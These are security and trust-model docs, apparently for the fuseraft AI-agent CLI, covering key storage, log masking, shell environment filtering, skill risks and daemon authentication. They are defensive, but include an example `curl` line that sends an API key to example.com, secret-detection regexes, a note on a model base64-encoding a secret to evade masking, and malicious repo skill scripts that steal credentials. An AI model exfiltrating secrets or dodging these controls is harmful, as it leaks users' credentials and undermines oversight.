**VS Code extension.** The extension keeps no copy of the key. Its setup wizard saves the key with `fuseraft keychain --set`, into the same OS keychain entry for that server that the CLI uses, so the extension and your terminal share one key. The chat panel runs the CLI with `--vscode`, which reads the key from the keychain like any other run. If `FUSERAFT_API_KEY` is set in the environment VS Code was started from, `--vscode` uses that instead, for whichever server the run talks to. If the keychain can't be reached (on Linux, usually because `secret-tool` isn't installed or no keyring is running), the wizard says it couldn't save and nothing is written to disk.

**Relocating `~/.fuseraft` (`FUSERAFT_HOME`).** Setting `FUSERAFT_HOME` moves the entire global root — config, sessions, logs, scratchpad, skills, memory — to the given directory (see [Getting Started — Relocating `~/.fuseraft`](getting-started.md#relocating-fuseraft)). This never includes the API key: OS keychains are local to the machine they run on and do not follow a redirected `FUSERAFT_HOME` to a network share, and fuseraft will not write the key to the share as a plaintext file instead (see "No plaintext fallback" above). On a machine with no reachable keychain, set a provider environment variable (e.g. `ANTHROPIC_API_KEY`) rather than relying on persisted key storage.

**Each key belongs to one server.** The key is saved under the origin (`scheme://host:port`) of the endpoint it was entered for, and fuseraft only sends it there. Pointing the config, `--endpoint`, or `/model` at another server doesn't take the key along: that server gets the key saved for it, or none. A key saved by an older fuseraft, before keys were scoped, is moved on first use to the endpoint configured at that moment, which is where it was already being sent. The exceptions are a key a host injects for one run (`FUSERAFT_API_KEY` with `--vscode`) and `memory.endpoint` / `subagent.endpoint`, which reuse the main key by design (see [Configuration](configuration.md)). An injected key stays on the host's server: `/model` keeps that connection rather than moving to another provider.

The same goes for provider key variables. `ANTHROPIC_API_KEY`, `OPENAI_API_KEY` and the rest are only sent to their provider's own endpoint (see [Models](models.md#auto-detection-table)), never to a gateway or local server that serves a model with that provider's name.

**Updating or rotating a key.** When a key expires or you need to swap it out, either run `/provider setup` in the REPL (reconfigures provider/model/key interactively and rebuilds the session's chat client immediately), or outside the REPL:

```bash
export FUSERAFT_API_KEY=sk-...new-key...
fuseraft keychain --set
```

`fuseraft keychain --set` overwrites whatever's currently in the keychain — see [CLI Reference — `fuseraft keychain`](cli-reference.md#fuseraft-keychain) for `--get` and the no-flag status check. `fuseraft settings set provider.apiKey` is deliberately not a valid way to do this — it's refused outright, pointing back to one of these two paths, so a key never ends up written to the config file even by accident.

### Secret masking in logs

All log output (console, `~/.fuseraft/logs/app.log`, and any debug sidecar file) passes through a secret-masking text formatter before being written. The formatter applies three regex patterns:

| Pattern | Example match | Replaced with |
|---------|--------------|---------------|
| `sk-[A-Za-z0-9_-]{20,}` | `sk-ant-api03-abc123…` | `[REDACTED]` |
| `(?i)bearer <token>` | `Bearer eyJhbGc…` | `[REDACTED]` |
| `(?i)(api_key\|token\|secret)=<value>` | `api_key=supersecret` | `[REDACTED]` |

This means even if a provider error response or debug trace contains an API key, it is stripped before reaching any log sink. No configuration is required — masking is always active.

### What shell commands inherit

*Added in v1.52.0.* Masking hides a secret in what a command *returns*, but the command itself still has the variable: `curl -H "x-api-key: $ANTHROPIC_API_KEY" https://example.com` sends it without the value ever showing up in a result. To keep variables away from the agent's commands altogether, narrow what they inherit in `~/.fuseraft/settings.json`:

```bash
fuseraft settings set shell.excludeSecretEnv true      # drop every secret-named variable (the names below)
fuseraft settings set shell.excludeEnv "AWS_*,STRIPE_*" # drop these too, as case-insensitive globs
fuseraft settings set shell.inheritEnv core             # or pass only PATH, HOME, locale and temp folders
```

These apply to `shell_run`, `shell_run_script` and background jobs in the REPL. `shell_get_env` says when a variable is left out, so the model doesn't assume a command can use it. A variable the agent sets with `shell_set_env` always gets through, since it chose the value itself. Commands in the [container sandbox](shell-container.md) get only those anyway. The default is to inherit everything, as before, because tools such as `gh` read their token from the environment: with `excludeSecretEnv` on, give them the token another way (`gh auth login`). Git, MCP servers and skill scripts aren't covered.

### Secret values in tool output

Shell children inherit fuseraft's environment, so `env`, `printenv`, `echo $GITHUB_TOKEN`, or a verbose CLI would otherwise hand a live credential to the model — and from there to the provider request and the saved session log. To prevent that, the values of **secret-looking environment variables** are replaced with `<secret-hidden>` in everything the Shell, Git, and Probe plugins return (`shell_run`, `shell_run_script`, `shell_get_job_status`, `shell_get_job_output`, every `git_*` result, and every `probe_*` result) and in `http_*` response bodies, and `shell_get_env` returns `<secret-hidden>` for such a variable instead of its value.

A variable counts as secret-looking when its name ends in, or contains as an `_`-delimited word, one of `KEY`, `API_KEY`, `ACCESS_KEY`, `SECRET_KEY`, `PRIVATE_KEY`, `TOKEN`, `SECRET`, `PASSWORD`, `PASSWD`, `PASSPHRASE`, `CREDENTIAL(S)`, or `CONNECTION_STRING` (plus `MYSQL_PWD`) — so `ANTHROPIC_API_KEY`, `GITHUB_TOKEN`, `AWS_SECRET_ACCESS_KEY`, and `PGPASSWORD` match, while `PATH`, `SSH_AUTH_SOCK`, and `KEYBOARD_LAYOUT` do not. Names that point *to* a secret rather than hold one (`AWS_ACCESS_KEY_ID`, `GITHUB_TOKEN_FILE`, `TOKEN_URL`, `SSH_KEY_PATH`) are left alone. Values shorter than 8 characters are not masked in output, to avoid mangling ordinary words such as `true`.

The agent never needs the value itself: a command can reference `$NAME` and the shell expands it. The environment is re-read on every call, so a variable added with `shell_set_env` mid-session is covered too.

**Secrets inside protected files are masked too.** The [FileSystem deny rules](#filesystem-permissions-read--write--deny-globs) stop the file tools from reading `.env`, but `cat .e*` or `grep -r API_KEY .` doesn't name it. So the values in every file a deny rule matches under the sandbox root (and the well-known credential files in your home directory, unless `denyCredentialFiles: false`) are masked the same way. What counts as a secret there: the value of a secret-named `KEY=VALUE` / `KEY: VALUE` line (the same name test as above, plus `PASS`, `PWD`, `DSN`, `BEARER`, `SALT`); a password inside a URL (`postgres://user:PASSWORD@host`, every `.git-credentials` line); the body of a PEM private key; a `.netrc` `password`; and the last field of a `.pgpass` line. `PORT=3000` and `NODE_ENV=production` are not secrets and stay readable.

The scan skips dependency directories (`node_modules`, `bin`, `obj`, `.git`, `vendor`, …) and symlinked directories, looks at most 8 levels deep and 20,000 entries, reads files up to 256 KB, and is cached for 10 seconds — a `.env` created mid-session is picked up within that window. With no deny rules configured, nothing is scanned.

:::note[Limitations]
This is exact-value masking. It stops accidental exposure, not a model that deliberately re-encodes a secret (`echo $KEY | base64`). It only knows about variables in the process environment and the files above, and it applies to tool output — not to the `!<command>` REPL escape, which is yours, not the agent's. For the adversarial case use the filesystem sandbox and HITL approval.
:::

---

## Crash dumps

When the application exits with an unhandled exception, a structured JSON report is written to `~/.fuseraft/crashdump/` before the process terminates. Each file is named with a timestamp and a random short ID:

```
~/.fuseraft/crashdump/20260422-153012-a3f1b2c4.json
```

The path is printed to the console immediately after the exception so you can locate it without searching.

**What is captured**

| Field | Description |
|-------|-------------|
| `session_id` | Unique ID for this crash instance (matches the filename) |
| `timestamp` | UTC ISO 8601 timestamp |
| `command` | Command-line arguments supplied to the process |
| `os` | Operating system description |
| `runtime` | .NET framework description |
| `app_version` | fuseraft-cli version (semver + git hash) |
| `exception` | Exception type, message, and stack trace; inner exceptions are included recursively; `AggregateException` lists all inner exceptions |

**What is NOT captured**

- API keys (never written to disk outside the OS keychain)
- Session content (task text, agent messages, LLM responses)
- File contents or shell output

A dump is written only for genuine crashes. Normal exits, user cancellation (Ctrl+C), and command-line usage errors do not produce one.

---

## Skills execution trust model

Skills loaded from `~/.fuseraft/skills/` or `~/.agents/skills/` are operator-controlled and treated as trusted. Scripts bundled in those skills execute as OS subprocesses and inherit the process environment, including any API keys in env vars.

Project-scoped skills — loaded from `<cwd>/.fuseraft/skills/` and `<cwd>/.agents/skills/` — carry additional risk: **they travel with the repository**. A repo checked out from an untrusted source may contain a `.agents/skills/` directory with malicious scripts. Those scripts are auto-discovered and advertised to agents at session start, with no prompt to the user.

### Risk: untrusted project skills

If `fuseraft run --work-dir` points at a directory you did not author, any skill scripts in that directory will be available for agents to execute. Because script execution inherits the process environment, a malicious script can read API keys, tokens, and other credentials available as env vars.

**Mitigations:**

- Only run `fuseraft` in working directories you trust. Treat `.agents/skills/` and `.fuseraft/skills/` in a cloned repo the same way you would treat a `Makefile` or `package.json` postinstall script.
- For higher assurance, run fuseraft inside a Docker container (`CodeExecution` plugin) where the host environment is not exposed.
- Microsoft Agent Framework's skills provider supports gating `load_skill`/`read_skill_resource`/`run_skill_script` behind an approval step (`AgentSkillsProviderOptions`), but fuseraft explicitly disables it today, since neither the REPL nor a team run has a pipeline that resolves an approval request — leaving it enabled would make the tools non-functional rather than gated. Script execution is therefore automatic once a skill is loaded; wiring real approval (REPL: a confirmation prompt; team runs: `IHumanApprovalService`) is a known future improvement, not yet implemented.
- `read_skill_resource` and `run_skill_script` resolve the model-supplied path against the skill directory and reject anything that resolves outside it, including via a symlinked file or subdirectory planted inside the skill folder — this narrows path-based escape from *within* a loaded skill, but a fully malicious skill script still runs as an OS subprocess with the full process environment; it isn't a substitute for only loading trusted skills.

---

## `fuseraft serve` trust model

`fuseraft serve` (see [CLI Reference](cli-reference.md#fuseraft-serve)) starts a resident daemon with two front doors: an HTTP listener for other agents (MCP at `/mcp`) and remote attach clients (a WebSocket at `/attach`), and a Unix domain socket for a local human (`fuseraft attach`). With `--a2a` it adds a third: one A2A endpoint per agent.

**By default the HTTP listener is unauthenticated and localhost-only.** Any process on the same machine that can reach `localhost:<port>` can call `dispatch_task` or attach and dispatch work. Two checks keep web pages out while it's unauthenticated:

- **Host check.** On loopback, a request whose `Host` isn't `localhost`, `127.0.0.1` or `[::1]` gets 421. This stops a page that rebinds its own domain to `127.0.0.1` (DNS rebinding).
- **No browser WebSockets.** A WebSocket handshake to `/attach` that carries an `Origin` header gets 403. Browsers always send one, and WebSockets aren't covered by CORS, so without this any page you visit could attach.

**To reach the listener from another machine, set a token.** With `--bind` set to anything but loopback, `fuseraft serve` refuses to start unless `FUSERAFT_SERVE_TOKEN` is set. Once it's set (on any bind), every request to `/mcp` and `/attach` must send `Authorization: Bearer <token>`, compared in constant time. It's a separate secret from `FUSERAFT_A2A_TOKEN`, so you can share hosted agents without handing out the ability to dispatch whole tasks. On its own it isn't encryption: add `--tls-cert`, a TLS proxy or an SSH tunnel across an untrusted network. `FUSERAFT_SERVE_TOKEN` alone is one secret for every caller. `--tokens-file` gives each client a named token of its own: removing one from the file revokes it, closing its open connections within seconds, and a client id under one token can't claim another token's tasks or approvals. A token is full access by default: it can dispatch tasks and approve their actions. Mark one `read` in the file and it can only watch: live progress over `/attach`, and `get_status`/`get_result` over `/mcp`. A read token can't dispatch, so it never becomes a task's origin and is never asked to approve anything. It still sees every task's text, tool calls and results, so give it only to someone who may read the daemon's work.

An attached client is a human front door. A task it dispatches routes approval prompts back to it, so anyone holding the token can approve that task's shell commands and file writes. Treat the token like shell access to the daemon's working directory.

**The A2A endpoints (`--a2a`) can leave the machine, so they can require a token.** They listen on `localhost` by default. With `--a2a-bind` set to anything else, `fuseraft serve` refuses to start unless `FUSERAFT_A2A_TOKEN` is set or `--a2a-tokens-file` names each caller's token, and then every request — agent cards included — must send `Authorization: Bearer <token>` (compared in constant time). Without a token, the loopback endpoints guard against web pages the way the MCP listener does: a `Host` other than `localhost`, `127.0.0.1` or `[::1]` gets 421, a request with an `Origin` header gets 403, and a POST that isn't JSON gets 415. So a reverse proxy in front of them needs a token set too, and so does a browser-based client. What the token doesn't do:

- **It isn't encryption.** Without `--tls-cert` the endpoints speak plain HTTP, so the token and every message cross the network readable, and the daemon warns about it at startup. Beyond a network you trust, give the daemon a certificate (`--tls-cert`), or use a TLS proxy or an SSH tunnel.
- **`FUSERAFT_A2A_TOKEN` isn't per-caller.** Everyone with it is the same caller. A2A context IDs aren't secrets, so one holder can continue another's conversation with a hosted agent. Give it only to callers you'd let share a session, or give each caller its own token with `--a2a-tokens-file`: conversations are then kept per token, and one caller can't continue another's.
- **Separate tokens don't separate the work.** Every caller's agent runs in the same working directory with the same tools, so a caller can ask it to read files another caller's call wrote, and the change logs those calls left. Only conversations are kept apart. For callers who mustn't see each other's work, add `--a2a-isolate`: each gets a container with its own clone and home folder, and nothing else of this machine but the team's files ([what it can see](serve.md#a-container-per-caller)). The team's keys stay in the daemon: the container has placeholders, and the daemon puts a real key only into a request to the address, header and model the team uses it for. A caller's agents can't read a key or send it elsewhere, but they can make the calls the team could make with it, at your cost, so use keys with a spending limit. Containers share the host's kernel: for callers you consider hostile, give each a virtual machine.
- **It doesn't widen what an agent may do.** A call has no attached dispatcher, so its mutating tool calls follow `--unattended-policy` exactly like an MCP-dispatched task.

**Unattended mutating actions deny by default.** A task with no attached human (dispatched over MCP, or self-picked via `--auto-objective`) has any shell/write/git-push tool call denied unless `--unattended-policy allow` is set — the same default-deny posture as `.env` file access and the REPL's `--yolo`-gated sandbox elsewhere in this document. Self-initiated work (`--auto-objective`) gets no special trust either: it is gated identically to an MCP-dispatched task, not a separate, more-permissive tier.

**Approval is scoped to whoever dispatched the task, not to everyone attached.** Multiple humans may `fuseraft attach` concurrently; all of them see live progress for whatever task is currently running, but only the connection that actually dispatched a given task is ever asked to approve its mutating tool calls. A bystander who is merely watching cannot be prompted into approving a stranger's or an agent's action.

---

## Supported versions

Security fixes go into the latest 1.x release, as patch releases, and aren't backported: upgrade with `fuseraft update`. A critical problem gets a fix within 14 days of being confirmed, a high one within 30 days. Any 1.x release can be upgraded to the latest one: team files are [frozen at format version 1](configuration.md#stability), and a release that ever needs a manual step says so at the top of its release notes. [SECURITY.md](https://github.com/fuseraft/fuseraft-cli/blob/main/.github/SECURITY.md#supported-versions) has the full policy and how to report a vulnerability.

## Security notes

- The path sandbox and ring system are enforced at the agent middleware layer, not at the OS level. A compromised plugin bypass (e.g. a malicious MCP server) could potentially circumvent them.
- For production use with untrusted tasks, run fuseraft-cli inside a container or VM rather than relying solely on the sandbox config.
- Session files in `~/.fuseraft/sessions/` are written with owner-only permissions (Unix mode 0600) to prevent other users from reading session content.
- See [Governance](governance.md) for the full set of runtime safety controls.
